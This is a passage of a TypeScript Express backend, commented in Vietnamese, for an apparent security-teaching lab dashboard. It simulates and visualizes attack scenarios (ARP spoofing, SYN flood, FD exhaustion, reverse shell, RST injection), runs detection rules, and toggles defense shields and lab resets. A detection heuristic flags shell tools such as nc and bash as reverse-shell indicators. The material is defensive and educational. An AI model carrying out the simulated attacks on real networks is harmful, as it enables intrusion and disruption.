 * Xóa rỗng toàn bộ Ring Buffer trong RAM
 */
app.delete('/api/telemetry/clear', (req: Request, res: Response) => {
  telemetryBuffer.clear();
  attackEvents.clear();
  socketMetrics.syn_recv = 0;
  socketMetrics.established = 12;
  socketMetrics.time_wait = 4;
  resetNetworkState();
  resetOsL7State();
  resetKillChainState();
  detectionEngine.reset();

  // Phát tín hiệu reset đến tất cả client đang kết nối
  io.emit('GOD_VIEW_RESET', {
    message: 'Telemetry buffer cleared by user.',
    timestamp: new Date().toISOString(),
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    metrics: socketMetrics,
    defense_layers: defense.getLayersState(),
    detection_snapshot: detectionEngine.getSnapshot(),
  });

  res.status(200).json({
    success: true,
    message: 'Đã xóa rỗng bộ đệm Telemetry Ring Buffer.',
  });
});

/**
 * POST /api/lab/reset
 * W6-T1 & W6-ALL: Nút bấm "Reset Lab 1-Chạm" (1-Touch Clean State Reset)
 * Khôi phục đồng bộ toàn hệ thống (Mạng L1/L2/L4 + HĐH pstree/lsof + Target App SQLite/Rate-Limit + 3 Lớp Khiên + Telemetry Buffer) trong < 3 giây
 */
function clearLocalTelemetryState() {
  telemetryBuffer.clear();
  attackEvents.clear();
  socketMetrics.syn_recv = 0;
  socketMetrics.established = 12;
  socketMetrics.time_wait = 4;
  socketMetrics.last_updated = new Date().toISOString();
  resetNetworkState();
  resetOsL7State();
  resetKillChainState();
  detectionEngine.reset();
}

async function performFullLabReset(): Promise<LabResetSummary> {
  const startTime = performance.now();
  isResettingLab = true;
  clearLocalTelemetryState();

  let targetResetResult;
  try {
    targetResetResult = await defense.resetTargetAndLayers();
  } finally {
    // Dọn lại một lần nữa sau khi các lệnh stop-all / reset từ 3 máy hoàn tất để loại bỏ hoàn toàn gói tin đến trễ trong lúc reset
    clearLocalTelemetryState();
    isResettingLab = false;
  }

  const elapsedMs = Math.max(1, Math.round(performance.now() - startTime));
  const now = new Date().toISOString();

  const summary: LabResetSummary = {
    network_arp_restored: true,
    mitm_disabled: true,
    os_reverse_shell_killed: true,
    fd_table_reset: true,
    telemetry_buffer_cleared: true,
    defense_shields_reset: true,
    target_app_reset: targetResetResult.target_reset,
    target_reset_details: targetResetResult.target_details,
    elapsed_ms: elapsedMs,
    within_3s_sla: elapsedMs <= 3000,
    timestamp: now,
  };

  broadcastDefense();
  broadcastAutoMitigation();
  io.emit('GOD_VIEW_RESET', {
    message: `Khôi phục trạng thái sạch toàn Lab 3 máy (1-Touch Reset) hoàn tất trong ${elapsedMs}ms (< 3000ms SLA).`,
    timestamp: now,
    reset_summary: {
      ...summary,
      target_blocklist_cleared: targetResetResult.target_blocklist_cleared,
      target_agent_reset: targetResetResult.target_agent_reset,
      attacker_reset: targetResetResult.attacker_reset,
    },
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    metrics: socketMetrics,
    defense_l3_state: defense.state,
    defense_layers: defense.getLayersState(),
    detection_snapshot: detectionEngine.getSnapshot(),
    auto_mitigation: defense.getAutoMitigationState(),
  });

  return summary;
}

app.post('/api/lab/reset', async (_req: Request, res: Response) => {
  const summary = await performFullLabReset();
  res.status(200).json({
    success: true,
    status: 'CLEAN_STATE_RESTORED',
    message: `Đã khôi phục trạng thái sạch toàn hệ thống (Mạng, HĐH, Target App & 3 Lớp Khiên) trong ${summary.elapsed_ms}ms.`,
    reset_summary: summary,
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    metrics: socketMetrics,
    defense_l1_network: defense.l1Network,
    defense_l2_os: defense.l2Os,
    defense_l3_app: defense.state,
    defense_layers: defense.getLayersState(),
  });
});

/**
 * GET /api/killchain/status
 * W6-ALL: Lấy trạng thái hiện tại của chuỗi tấn công liên hoàn 5 giai đoạn (Kill Chain)
 */
app.get('/api/killchain/status', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    kill_chain: killChainState,
    defense_layers: defense.getLayersState(),
  });
});

/**
 * POST /api/killchain/reset
 * Đặt lại thanh tiến trình Kill Chain về trạng thái IDLE
 */
app.post('/api/killchain/reset', (_req: Request, res: Response) => {
  resetKillChainState();
  io.emit('KILL_CHAIN_UPDATE', {
    kill_chain: killChainState,
    defense_layers: defense.getLayersState(),
  });
  res.status(200).json({
    success: true,
    kill_chain: killChainState,
  });
});

/**
 * GET /api/telemetry/network
 * Trả về trạng thái mạng L2/L4 hiện tại (ARP Cache, MitM Sniffing, RST Injection, SYN History)
 */
app.get('/api/telemetry/network', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    network_state: networkState,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/telemetry/network
 * Cập nhật trạng thái tấn công mạng L2/L4 từ Telemetry Agent (W2-T2 / W3-T2) hoặc bảng điều khiển Demo
 */
app.post('/api/telemetry/network', (req: Request, res: Response) => {
  const body = req.body || {};

  if (body.action === 'reset_arp') {
    networkState.mitm_active = false;
    networkState.arp_table = createCleanArpTable();
    networkState.last_updated = new Date().toISOString();
  } else if (body.action === 'poison_arp' || body.mitm_active === true) {
    poisonArpCache(typeof body.hacker_mac === 'string' ? body.hacker_mac : DEFAULT_MACS.attacker);
  } else if (body.mitm_active === false) {
    networkState.mitm_active = false;
    networkState.arp_table = createCleanArpTable();
  }

  if (Array.isArray(body.arp_table)) {
    networkState.arp_table = body.arp_table;
    networkState.mitm_active = body.arp_table.some((entry: ArpCacheEntry) => Boolean(entry.spoofed));
    networkState.last_updated = new Date().toISOString();
  }

  if (body.sniffed_packet && typeof body.sniffed_packet === 'object') {
    appendSniffedPacket(body.sniffed_packet);
  }

  if (body.rst_event && typeof body.rst_event === 'object') {
    networkState.rst_injection = {
      active: true,
      disrupted_sessions: networkState.rst_injection.disrupted_sessions + 1,
      last_rst_at: new Date().toISOString(),
      last_seq_num: typeof body.rst_event.seq_num === 'number' ? body.rst_event.seq_num : 402918231,
      victim_ip: body.rst_event.victim_ip || config.nodes.client,
      target_ip: body.rst_event.target_ip || config.nodes.target,
    };
  }

  if (typeof body.syn_recv === 'number') {
    socketMetrics.syn_recv = Math.max(0, Math.min(250, body.syn_recv));
    recordSynHistory(socketMetrics.syn_recv);
  }

  io.emit('NETWORK_STATE_UPDATE', {
    network_state: networkState,
    metrics: socketMetrics,
  });

  res.status(200).json({
    success: true,
    network_state: networkState,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/telemetry/host
 * Điểm tiếp nhận thông số Kernel/OS & Network (/proc/net/tcp, /proc/net/arp, lsof, pstree) từ Telemetry Agent
 */
app.post('/api/telemetry/host', (req: Request, res: Response) => {
  const { metrics, arp_table, pstree, reverse_shell } = req.body || {};
  if (!metrics || typeof metrics !== 'object') {
    res.status(400).json({ success: false, message: 'Missing metrics payload' });
    return;
  }

  if (typeof metrics.tcp_established === 'number') socketMetrics.established = metrics.tcp_established;
  if (typeof metrics.tcp_syn_recv === 'number') {
    socketMetrics.syn_recv = metrics.tcp_syn_recv;
    recordSynHistory(socketMetrics.syn_recv);
  }
  if (typeof metrics.tcp_time_wait === 'number') socketMetrics.time_wait = metrics.tcp_time_wait;
  socketMetrics.source = 'host_agent';
  socketMetrics.last_updated = new Date().toISOString();
  const hostNode = typeof req.body?.node === 'string' ? req.body.node : 'target-server';
  lanHeartbeat.recordSighting(hostNode === 'client' ? 'client_host_agent' : 'target_host_agent');

  if (Array.isArray(arp_table)) {
    networkState.arp_table = arp_table;
    networkState.mitm_active = arp_table.some((entry: ArpCacheEntry) => Boolean(entry.spoofed));
    networkState.last_updated = socketMetrics.last_updated;
  }

  if (typeof metrics.open_fds === 'number') {
    updateFdMetrics(
      metrics.open_fds,
      typeof metrics.max_fds === 'number' ? metrics.max_fds : undefined,
    );
  }
  if (typeof metrics.process_count === 'number') {
    osL7State.fd_metrics.process_count = metrics.process_count;
  }
  if (Array.isArray(metrics.suspicious_processes)) {
    osL7State.suspicious_processes = metrics.suspicious_processes;
    const hasShell = metrics.suspicious_processes.some(
      (p: string) => p.includes('/bin/sh') || p.includes('nc') || p.includes('bash'),
    );
    if (hasShell && !osL7State.reverse_shell.active) {
      spawnReverseShellInTree(metrics.suspicious_processes.join(' -> '));
    }
  }
  if (Array.isArray(pstree) && pstree.length > 0) {
    osL7State.pstree = pstree;
    osL7State.fd_metrics.process_count = countTreeProcesses(pstree);
  }
  if (reverse_shell && typeof reverse_shell === 'object') {
    osL7State.reverse_shell = {
      ...osL7State.reverse_shell,
      ...reverse_shell,
    };
  }
  osL7State.last_updated = socketMetrics.last_updated;

  io.emit('NETWORK_STATE_UPDATE', {
    network_state: networkState,
    metrics: socketMetrics,
  });
  io.emit('OS_L7_STATE_UPDATE', {
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });

  // F2-T1: Đánh giá tập luật L1/L2 trên thông số Host Telemetry thật (/proc/net/tcp, ARP, lsof, pstree)
  const hostRuleHits = detectionEngine.evaluateHostTelemetry(
    {
      metrics,
      arp_table: Array.isArray(arp_table) ? arp_table : undefined,
      reverse_shell: reverse_shell && typeof reverse_shell === 'object' ? reverse_shell : undefined,
    },
    defense.getLayersState(),
    { target: config.nodes.target, attacker: config.nodes.attacker },
  );
  if (hostRuleHits.length > 0) {
    void processRuleHitsWithAutoMitigation(hostRuleHits);
  }

  res.status(200).json({
    success: true,
    metrics_updated: true,
    metrics: socketMetrics,
    network_state: networkState,
    os_l7_state: osL7State,
    rule_hits: hostRuleHits,
  });
});

/**
 * GET /api/telemetry/os
 * Trả về trạng thái giám sát HĐH & Tầng Ứng dụng L7 (Task W4-T1: pstree, reverse_shell, fd_metrics, l7_alerts)
 */
app.get('/api/telemetry/os', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/telemetry/os
 * Cập nhật hoặc khôi phục trạng thái HĐH & L7 (Task W4-T1 / W4-T2)
 */
app.post('/api/telemetry/os', (req: Request, res: Response) => {
  const body = req.body || {};

  if (body.action === 'reset_os') {
    osL7State.pstree = createCleanProcessTree();
    osL7State.suspicious_processes = [];
    osL7State.reverse_shell = {
      active: false,
      spawned_at: null,
      shell_cmd: null,
      server_ip: config.nodes.target,
      hacker_ip: config.nodes.attacker,
      hacker_port: 4444,
      pid: null,
    };
    osL7State.fd_metrics = {
      open_fds: 42,
      max_fds: 1024,
      peak_fds: 42,
      status: 'NORMAL',
      suspicious_files: [],
      process_count: 4,
    };
    osL7State.last_updated = new Date().toISOString();
  } else if (body.action === 'spawn_reverse_shell' || body.reverse_shell_active === true) {
    spawnReverseShellInTree(
      typeof body.shell_cmd === 'string' ? body.shell_cmd : undefined,
      typeof body.hacker_port === 'number' ? body.hacker_port : 4444,
    );
  }

  if (typeof body.open_fds === 'number') {
    updateFdMetrics(
      body.open_fds,
      typeof body.max_fds === 'number' ? body.max_fds : undefined,
      typeof body.suspicious_file === 'string' ? body.suspicious_file : undefined,
    );
  }

  if (Array.isArray(body.pstree) && body.pstree.length > 0) {
    osL7State.pstree = body.pstree;
    osL7State.fd_metrics.process_count = countTreeProcesses(body.pstree);
  }

  io.emit('OS_L7_STATE_UPDATE', {
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });

  res.status(200).json({
    success: true,
    os_l7_state: osL7State,
    metrics: socketMetrics,
  });
});

/**
 * POST /api/defense/toggle
 * Chuyển tiếp (proxy) lệnh bật/tắt khiên L1 (Network), L2 (OS) hoặc L3 (App) và đồng bộ hóa qua WebSocket (Task W5-T1)
 */
function applyLayerSideEffects(layer: 'l1' | 'l2', active: boolean) {
  if (layer === 'l1' && active) {
    // Khi bật Khiên Mạng L1 (Static ARP + iptables): khóa cứng bảng ARP sạch, tắt MitM và hạ SYN_RECV
    networkState.mitm_active = false;
    networkState.arp_table = createCleanArpTable();
    networkState.rst_injection.active = false;
    socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv, 12);
    recordSynHistory(socketMetrics.syn_recv);
    io.emit('NETWORK_STATE_UPDATE', {
      network_state: networkState,
      metrics: socketMetrics,
    });
  } else if (layer === 'l2') {
    if (active) {
      // Khi bật Khiên HĐH L2 (tcp_syncookies=1, ulimit -n 512, cgroups, nologin): ngắt Reverse Shell & giới hạn FD
      osL7State.pstree = createCleanProcessTree();
      osL7State.suspicious_processes = [];
      osL7State.reverse_shell = {
        ...osL7State.reverse_shell,
        active: false,
        spawned_at: null,
        shell_cmd: null,
        pid: null,
      };
      osL7State.fd_metrics.max_fds = 512;
      osL7State.fd_metrics.process_count = 4;
      updateFdMetrics(Math.min(osL7State.fd_metrics.open_fds, 42), 512);
      socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv, 24);
      recordSynHistory(socketMetrics.syn_recv);
    } else {
      osL7State.fd_metrics.max_fds = 1024;
      updateFdMetrics(osL7State.fd_metrics.open_fds, 1024);
    }
    io.emit('OS_L7_STATE_UPDATE', {
      os_l7_state: osL7State,
      metrics: socketMetrics,
    });
  }
}

function broadcastDefense() {
  const payload = {
    defense_l3_state: defense.state,
    defense_l1_network: defense.l1Network,
    defense_l2_os: defense.l2Os,
    defense_layers: defense.getLayersState(),
    current_state: defense.currentState,
    proxied_to_target: defense.state !== null,
    updated_at: new Date().toISOString(),
  };
  io.emit('DEFENSE_TOGGLED', payload);
  return payload;
}

// Changes made in ElectroShop/Swagger must reach already connected dashboards.
let defensePollBusy = false;
let defensePollTicks = 0;
const defensePoll = setInterval(async () => {
  if (defensePollBusy || isResettingLab) return;
  defensePollBusy = true;
  defensePollTicks += 1;
  const previous = JSON.stringify(defense.currentState);
  try {
    await defense.read();
  } catch {
    /* null state is broadcast below */
  }
  try {
    const expiredRemoved = defense.pruneExpiredBlocklist();
    let blocklistChanged = expiredRemoved.length > 0;
    if (defensePollTicks % 3 === 0) {
      const synced = await defense.syncBlocklistFromTarget();
      if (synced) blocklistChanged = true;
    }
    if (blocklistChanged && !isResettingLab) {
      broadcastAutoMitigation();
    }
  } catch {
    // Ignore transient blocklist sync errors
  } finally {
    if (previous !== JSON.stringify(defense.currentState)) broadcastDefense();
    defensePollBusy = false;
  }
}, 1000);
defensePoll.unref();
server.on('close', () => clearInterval(defensePoll));

app.post('/api/defense/toggle', async (req: Request, res: Response) => {
  const { layer, enabled, flag } = req.body || {};
  if (layer !== undefined && !isDefenseLayerId(layer)) {
    res.status(400).json({
      success: false,
      message: 'layer must be one of: l1, l2, l3',
    });
    return;
  }
  if (enabled !== undefined && typeof enabled !== 'boolean') {
    res.status(400).json({ success: false, message: 'enabled must be boolean' });
    return;
  }
  if (flag !== undefined && !isDefenseSubFlag(flag)) {
    res.status(400).json({
      success: false,
      message: 'flag must be one of: anti_sqli, rate_limit, input_sanitization',
    });
    return;
  }

  // W5-T1 & F4-ALL: Bật/tắt độc lập Lớp Khiên Mạng (L1) hoặc Lớp Khiên Hệ điều hành (L2) & đồng bộ tới Máy 1 Defense Agent (:18080)
  if (layer === 'l1' || layer === 'l2') {
    const { active: newLayerState, agent_synced } = await defense.setLayerAndSync(layer, enabled);
    applyLayerSideEffects(layer, newLayerState);
    broadcastDefense();
    const label = layer === 'l1' ? 'Khiên Mạng L1 (Static ARP & iptables)' : 'Khiên HĐH L2 (Syncookies, ulimit & nologin)';
    res.json({
      success: true,
      layer,
      agent_synced,
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: defense.state,
      defense_layers: defense.getLayersState(),
      current_state: defense.currentState,
      proxied_to_target: defense.state !== null,
      message: `${label} hiện đang: ${newLayerState ? 'BẬT (SECURED)' : 'TẮT (VULNERABLE)'}`,
    });
    return;
  }

  try {
    await defense.change({ enabled, flag });
    broadcastDefense();
    res.json({
      success: true,
      layer: 'l3',
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: defense.state,
      defense_layers: defense.getLayersState(),
      current_state: defense.currentState,
      proxied_to_target: true,
      message: `Khiên phòng thủ L3/L7 hiện đang: ${defense.state ? 'BẬT (SECURED)' : 'TẮT (VULNERABLE)'}`,
    });
  } catch {
    broadcastDefense();
    res.status(502).json({
      success: false,
      layer: 'l3',
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: null,
      defense_layers: defense.getLayersState(),
      current_state: null,
      proxied_to_target: false,
      message: 'Không xác nhận được trạng thái từ Target. Hãy kiểm tra kết nối.',
    });
  }
});

app.get('/api/defense/status', async (_req: Request, res: Response) => {
  try {
    await defense.read();
    broadcastDefense();
    res.json({
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: defense.state,
      defense_layers: defense.getLayersState(),
      current_state: defense.currentState,
      target_url: config.targetAppUrl,
      proxied_to_target: true,
    });
  } catch {
    broadcastDefense();
    res.status(502).json({
      defense_l1_network: defense.l1Network,
      defense_l2_os: defense.l2Os,
      defense_l3_app: null,
      defense_layers: defense.getLayersState(),
      current_state: null,
      proxied_to_target: false,
    });
  }
});

// Attack events are not HTTP logs. Preserve the worker evidence and run_id.
app.post('/api/events/attack', (req: Request, res: Response) => {
  const event = req.body;
  if (!validateAttack(event) || (event.event_type === 'WORKER_EVENT' && event.payload.run_id !== event.run_id)) {
    res.status(400).json({ success: false, message: 'Invalid attacker event v1' });
    return;
  }
  const existing = attackEvents.get(event.event_id);
  if (existing) {
    res.json({
      success: true,
      duplicate: true,
      event_id: event.event_id,
      status: 'PROCESSED_AND_BROADCASTED',
    });
    return;
  }
  attackEvents.set(event.event_id, event);
  if (attackEvents.size > config.maxBufferSize) attackEvents.delete(attackEvents.keys().next().value!);
  lanHeartbeat.recordSighting('attacker_events');

  const p = (event.payload || {}) as Record<string, unknown>;
  const resultObj = typeof p.result === 'object' && p.result !== null
    ? (p.result as Record<string, unknown>)
    : {};
  const isActiveOrDone =
    p.state === 'STARTING' ||
    p.state === 'RUNNING' ||
    p.type === 'progress' ||
    p.type === 'result' ||
    p.state === 'COMPLETED';
  const outcomeBlocked = resultObj.outcome === 'BLOCKED';

  if (event.scenario === 'S1' && isActiveOrDone) {
    const blocked = Boolean(defense.l2Os || outcomeBlocked);
    if (!blocked && (p.type === 'progress' || p.type === 'result' || p.state === 'COMPLETED')) {
      spawnReverseShellInTree('ssh_chain -> remote command execution');
    }
    updateKillChainStageFromTag('COMMAND_INJECTION', blocked, blocked ? 'L2_OS_KERNEL_SHIELD' : null);
    io.emit('OS_L7_STATE_UPDATE', { os_l7_state: osL7State, metrics: socketMetrics });
    io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
  } else if (event.scenario === 'S2') {
    // Đồng bộ biểu đồ SYN_RECV khi nhận sự kiện kịch bản S2 (TCP SYN Flood) từ Attacker (tôn trọng Khiên L1/L2)
    if (p.state === 'STARTING' || p.state === 'RUNNING' || p.type === 'progress') {
      const blocked = Boolean(defense.l1Network || defense.l2Os || outcomeBlocked);
      if (defense.l1Network || outcomeBlocked) {
        socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 2, 18);
      } else if (defense.l2Os) {
        socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 6, 32);
      } else {
        socketMetrics.syn_recv = Math.min(250, Math.max(socketMetrics.syn_recv + 35, 95));
      }
      recordSynHistory(socketMetrics.syn_recv);
      const shield = defense.l1Network ? 'L1_NETWORK_SHIELD' : defense.l2Os ? 'L2_OS_KERNEL_SHIELD' : null;
      updateKillChainStageFromTag('SYN_FLOOD', blocked, shield);
      io.emit('NETWORK_STATE_UPDATE', { network_state: networkState, metrics: socketMetrics });
      io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
    }
  } else if (event.scenario === 'S3') {
    // Đồng bộ đồng hồ File Descriptors (lsof) khi nhận sự kiện kịch bản S3 (FD Exhaustion) — tôn trọng Khiên L2 OS
    const measurements = typeof p.measurements === 'object' && p.measurements !== null
      ? (p.measurements as Record<string, unknown>)
      : {};
    const resultMeasurements = typeof resultObj.measurements === 'object' && resultObj.measurements !== null
      ? (resultObj.measurements as Record<string, unknown>)
      : {};

    if (isActiveOrDone) {
      const blocked = Boolean(defense.l2Os || outcomeBlocked);
      if (blocked) {
        updateFdMetrics(Math.min(180, osL7State.fd_metrics.open_fds + 24), 512);
      } else {
        const opened = typeof resultMeasurements.opened_fds === 'number'
          ? resultMeasurements.opened_fds
          : typeof measurements.requested_fds === 'number'
            ? measurements.requested_fds
            : typeof p.opened_count === 'number'
              ? p.opened_count
              : typeof p.max_fds === 'number'
                ? p.max_fds
                : 920;
        const limitVal = typeof resultMeasurements.soft_limit === 'number'
          ? resultMeasurements.soft_limit
          : typeof p.soft_limit === 'number'
            ? p.soft_limit
            : osL7State.fd_metrics.max_fds;
        const hitEmfile = Boolean(resultMeasurements.hit_emfile);
        const effectiveOpen = hitEmfile ? limitVal : Math.max(opened, Math.round(limitVal * 0.9));
        updateFdMetrics(effectiveOpen, limitVal, '/tmp/pbl4_fd_exhaust_*');
      }
      updateKillChainStageFromTag('FD_EXHAUSTION', blocked, blocked ? 'L2_OS_KERNEL_SHIELD' : null);
      io.emit('OS_L7_STATE_UPDATE', { os_l7_state: osL7State, metrics: socketMetrics });
      io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
    }
  } else if (event.scenario === 'S4' && isActiveOrDone) {
    const blocked = Boolean(defense.state || outcomeBlocked);
    updateKillChainStageFromTag('PATH_TRAVERSAL', blocked, blocked ? 'L3_APP_SHIELD' : null);
    io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
  } else if (event.scenario === 'S5' && isActiveOrDone) {
    const blocked = Boolean(defense.l1Network || outcomeBlocked);
    if (!blocked && p.peer_binding === 'MISMATCH') {
      poisonArpCache();
    }
    updateKillChainStageFromTag('ARP_SPOOF', blocked, blocked ? 'L1_NETWORK_SHIELD' : null);
    io.emit('NETWORK_STATE_UPDATE', { network_state: networkState, metrics: socketMetrics });
    io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
  } else if (event.scenario === 'S6' && isActiveOrDone) {
    const blocked = Boolean(defense.l1Network || outcomeBlocked);
    if (!blocked && p.type === 'progress') {
      networkState.rst_injection = {
        active: true,
        disrupted_sessions: networkState.rst_injection.disrupted_sessions + 1,
        last_rst_at: new Date().toISOString(),
        last_seq_num: Math.floor(100000000 + Math.random() * 900000000),
        victim_ip: config.nodes.client,
        target_ip: config.nodes.target,
      };
    }
    updateKillChainStageFromTag('RST_INJECTION', blocked, blocked ? 'L1_NETWORK_SHIELD' : null);
    io.emit('NETWORK_STATE_UPDATE', { network_state: networkState, metrics: socketMetrics });
    io.emit('KILL_CHAIN_UPDATE', { kill_chain: killChainState, defense_layers: defense.getLayersState() });
  }

  const atkRuleHit = detectionEngine.evaluateAttackEvent(event, defense.getLayersState());
  const atkPacket = detectionEngine.recordAttackEventPacket(
    event,
    defense.getLayersState(),
    atkRuleHit,
  );
  if (atkPacket) {
    io.emit('PACKET_CAPTURE_UPDATE', {
      packets: [atkPacket],
      packet_stats: detectionEngine.getPacketStats(),
    });
  }
  if (atkRuleHit) {
    void processRuleHitsWithAutoMitigation([atkRuleHit]);
  }

  io.emit('ATTACK_EVENT', event);
  res.json({
    success: true,
    duplicate: false,
    event_id: event.event_id,
    status: 'PROCESSED_AND_BROADCASTED',
    rule_hit: atkRuleHit,
  });
});

app.get('/api/events/attack', (req: Request, res: Response) => {
  const events = [...attackEvents.values()].filter(event => !req.query.run_id || event.run_id === req.query.run_id);
  res.json({ count: events.length, capacity: config.maxBufferSize, events });
});

// ==========================================
// F2-T1: LIVE PACKET CAPTURE & DETECTION RULES ENGINE APIs
// ==========================================

/**
 * POST /api/telemetry/packets
 * Nhận gói tin thật (đơn lẻ hoặc batch { packets: [...] }) từ Live Packet Sniffer Agent (TV2 Scapy/tcpdump/libpcap)
 * Quy trình: Đọc (Capture) -> Phân tích (Detection Rules Engine) -> Đánh chặn (OBSERVED / FLAGGED / DROPPED)
 */
app.post('/api/telemetry/packets', (req: Request, res: Response) => {
  const body = req.body;
  const rawList: Partial<CapturedPacketEvent>[] = Array.isArray(body?.packets)
    ? body.packets
    : Array.isArray(body)
      ? body
      : body && typeof body === 'object'
        ? [body]
        : [];

  if (rawList.length === 0) {
    res.status(400).json({
      success: false,
      message: 'Payload gói tin trống. Gửi 1 đối tượng CapturedPacketEvent hoặc { packets: [...] }.',
    });
    return;
  }

  lanHeartbeat.recordSighting('target_packet_sniffer');
  const defenseState = defense.getLayersState();
  const acceptedPackets: CapturedPacketEvent[] = [];
  const generatedHits = [];
  const errors: string[] = [];

  for (const item of rawList.slice(0, 100)) {
    try {
      const result = detectionEngine.ingestCapturedPacket(item, defenseState, config.nodes);
      acceptedPackets.push(result.packet);
      if (result.rule_hit) {
        generatedHits.push(result.rule_hit);
      }
    } catch (err) {
      errors.push(err instanceof Error ? err.message : 'Invalid packet payload');
    }
  }

  if (acceptedPackets.length === 0) {
    res.status(400).json({
      success: false,
      message: errors[0] || 'Không có gói tin hợp lệ nào trong payload.',
      errors,
    });
    return;
  }

  io.emit('PACKET_CAPTURE_UPDATE', {
    packets: acceptedPackets,
    packet_stats: detectionEngine.getPacketStats(),
  });
  if (generatedHits.length > 0) {
    void processRuleHitsWithAutoMitigation(generatedHits);
  }

  res.status(200).json({
    success: true,
    ingested_count: acceptedPackets.length,
    rule_hits_count: generatedHits.length,
    packets: acceptedPackets,
    rule_hits: generatedHits,
    packet_stats: detectionEngine.getPacketStats(),
    errors: errors.length > 0 ? errors : undefined,
  });
});

/**
 * GET /api/telemetry/packets
 * Trả về danh sách gói tin bắt được gần nhất cho Live Packet Inspector
 */
app.get('/api/telemetry/packets', (req: Request, res: Response) => {
  const protocol = typeof req.query.protocol === 'string' ? req.query.protocol : undefined;
  const verdict = typeof req.query.verdict === 'string' ? req.query.verdict : undefined;
  const osiLayer = typeof req.query.osi_layer === 'string' ? parseInt(req.query.osi_layer, 10) : undefined;
  const limit = typeof req.query.limit === 'string' ? parseInt(req.query.limit, 10) : undefined;
  const packets = detectionEngine.getCapturedPackets({
    protocol,
    verdict,
    osi_layer: osiLayer,
    limit,
  });
  res.status(200).json({
    success: true,
    count: packets.length,
    packet_stats: detectionEngine.getPacketStats(),
    packets,
  });
});

/**
 * GET /api/rules — Lấy toàn bộ danh mục Detection Rules (12 luật L1/L2/L3), thống kê và cảnh báo gần nhất
 */
app.get('/api/rules', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    rules: detectionEngine.getRules(),
    rule_stats: detectionEngine.getRuleStats(),
    hits: detectionEngine.getRuleHits({ limit: 100 }),
  });
});

/**
 * PATCH /api/rules/:ruleId — Bật/tắt hoặc điều chỉnh ngưỡng một Detection Rule lúc runtime
 */
app.patch('/api/rules/:ruleId', (req: Request, res: Response) => {
  const { ruleId } = req.params;
  const { enabled, threshold_value, threshold_label } = req.body || {};
  const updated = detectionEngine.updateRule(ruleId, {
    enabled: typeof enabled === 'boolean' ? enabled : undefined,
    threshold_value:
      typeof threshold_value === 'number' || typeof threshold_value === 'string'
        ? threshold_value
        : undefined,
    threshold_label: typeof threshold_label === 'string' ? threshold_label : undefined,
  });
  if (!updated) {
    res.status(404).json({
      success: false,
      message: `Không tìm thấy Detection Rule: ${ruleId}`,
    });
    return;
  }
  io.emit('RULES_CATALOG_UPDATE', {
    rules: detectionEngine.getRules(),
    rule_stats: detectionEngine.getRuleStats(),
  });
  res.status(200).json({
    success: true,
    rule: updated,
    rule_stats: detectionEngine.getRuleStats(),
  });
});

/**
 * GET /api/rules/hits — Lấy danh sách cảnh báo vi phạm tập luật (Rule Alerts)
 */
app.get('/api/rules/hits', (req: Request, res: Response) => {
  const layer = typeof req.query.layer === 'string' ? req.query.layer : undefined;
  const rule_id = typeof req.query.rule_id === 'string' ? req.query.rule_id : undefined;
  const limit = typeof req.query.limit === 'string' ? parseInt(req.query.limit, 10) : undefined;
  const hits = detectionEngine.getRuleHits({ layer, rule_id, limit });
  res.status(200).json({
    success: true,
    count: hits.length,
    rule_stats: detectionEngine.getRuleStats(),
    hits,
  });
});

// ==========================================
// F3-T1: AUTO-MITIGATION & ACTIVE IP BLOCKLIST APIs (AUTO vs. MANUAL)
// ==========================================

/**
 * GET /api/defense/auto-mitigation — Trạng thái công tắc Auto-Mitigation & danh sách IP bị chặn
 */
app.get('/api/defense/auto-mitigation', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    auto_mitigation: defense.getAutoMitigationState(),
  });
});

/**
 * POST /api/defense/auto-mitigation — Bật/tắt chế độ Tự động chặn (Auto-Mitigation)
 */
app.post('/api/defense/auto-mitigation', async (req: Request, res: Response) => {
  const { enabled, auto_block_ip, auto_enable_shield } = req.body || {};
  const current = defense.getAutoMitigationState();
  const nextEnabled = typeof enabled === 'boolean' ? enabled : !current.enabled;
  const updated = await defense.setAutoMitigation({
    enabled: nextEnabled,
    auto_block_ip: typeof auto_block_ip === 'boolean' ? auto_block_ip : undefined,
    auto_enable_shield: typeof auto_enable_shield === 'boolean' ? auto_enable_shield : undefined,
  });
  broadcastAutoMitigation();
  res.status(200).json({
    success: true,
    message: `Chế độ Auto-Mitigation hiện đang: ${updated.enabled ? 'BẬT (ARMED)' : 'TẮT (MANUAL ONLY)'}`,
    auto_mitigation: updated,
  });
});

/**
 * GET /api/defense/blocklist — Lấy bảng ACTIVE IP BLOCKLIST (phân biệt nguồn AUTO_RULE vs MANUAL_ADMIN)
 */
app.get('/api/defense/blocklist', async (_req: Request, res: Response) => {
  const synced = await defense.syncBlocklistFromTarget();
  if (synced) {
    broadcastAutoMitigation();
  }
